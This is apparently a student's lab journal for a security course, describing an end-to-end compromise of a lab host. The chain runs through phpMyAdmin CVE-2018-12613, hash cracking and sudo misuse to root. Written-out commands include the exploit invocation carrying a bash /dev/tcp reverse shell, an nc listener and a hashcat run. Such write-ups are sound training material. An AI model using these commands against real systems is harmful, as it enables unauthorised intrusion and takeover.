# 🛠️ SEC-335 Tech Journal – Lab 10.2: Nancurunír

## 🧙‍♂️ Project Theme
**Target:** `nancurunir.shire.org`  
**Team:** Fellowship Security Solutions  
**Pentester:** Andrei the Grey

---

## 🧪 Technical Process Summary

### 🔍 Reconnaissance

- Performed initial scan using Nmap:
  ```bash
  nmap -sV -sC -oA nancurunir 10.0.5.28
  ```
 
![Screenshot 2025-04-08 120914](https://github.com/user-attachments/assets/307b6294-26fa-4d17-8422-a6d9d6706ff5)


- Discovered phpMyAdmin 4.8.1 accessible at `/phpmyadmin`.

---

### 🚪 Foothold

- Found valid login credentials:
  - Username: `gandalf`
  - Password: `shallnotpass`

- Used [Exploit-DB 50457](https://www.exploit-db.com/exploits/50457) to exploit CVE-2018-12613:
  ```bash
  python3 pma_rce.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass \
    "bash -c 'exec bash -i &>/dev/tcp/10.0.17.45/4444 <&1'"
  ```

- Listener on Kali:
  ```bash
  nc -lvnp 4444
  ```

- Successfully received shell as `www-data`.

![Screenshot 2025-04-08 120812](https://github.com/user-attachments/assets/7415dffc-c19f-4c32-88bb-60e2c0fda4fd)

---

### 📈 Privilege Escalation

- Found a MySQL password hash for root:
  ```
  *2B72EB4F3B82A23BA998F7F76675B83FE9FE8DDC8
  ```

- Cracked hash using `hashcat`:
  ```bash
  hashcat -m 300 hash.txt /usr/share/wordlists/rockyou.txt --force
  ```
  - Cracked password: `gandalfthewhite`

![Screenshot 2025-04-08 120652](https://github.com/user-attachments/assets/2a24f7eb-854c-4632-83b4-0fca8d3d9e29)

- Switched to user `gandalf`:
  ```bash
  su gandalf
  Password: gandalfthewhite
  ```

- Upgraded to full TTY shell:
  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  ```

- Escalated to root:
  ```bash
  sudo -S su
  Password: gandalfthewhite
  ```

![image](https://github.com/user-attachments/assets/b56803fc-a368-434f-a150-50e3318aaf1c)

---

### 🏁 Flags

- **User Flag**:
  ```bash
  cat /home/gandalf/user-flag.txt
  82745644-c7f3-4250-acba-aa453abb2249
  ```

- **Root Flag**:
  ```bash
  cat /root/root-flag.txt
  22815793-a31c-42e5-ab46-a42241152c26
  ```
![image](https://github.com/user-attachments/assets/05a9f30f-5377-45c5-bc8c-a777a2c70748)

![image](https://github.com/user-attachments/assets/89c6c072-660e-4cd0-92c5-41e4ea8b8ba2)

---

## 💭 Reflection

### 🧠 Challenges Faced
- Reverse shell wouldn’t initially connect due to quoting issues in the Python script.
- Could not locate flags at first using `cat`; resolved using `find`.
- Initially thought phpMyAdmin was off-limits, which added confusion.
- Shell lacked TTY which blocked `sudo` until fixed with Python `pty.spawn()`.

### 💡 Lessons Learned
- Learned how to weaponize CVE-2018-12613 for authenticated RCE.
- Gained experience cracking MySQL native password hashes with Hashcat.
- Understood how misconfigured sudo access and password reuse lead to full system compromise.
- Practiced chain exploitation: foothold → lateral movement → root.

---

## ✅ Summary
This lab was a complete end-to-end compromise starting from web login to full root. By chaining a known phpMyAdmin vulnerability with password hash cracking and a sudo misconfiguration, I was able to achieve total control over the Nancurunír target system. Every step reinforced real-world offensive security techniques.

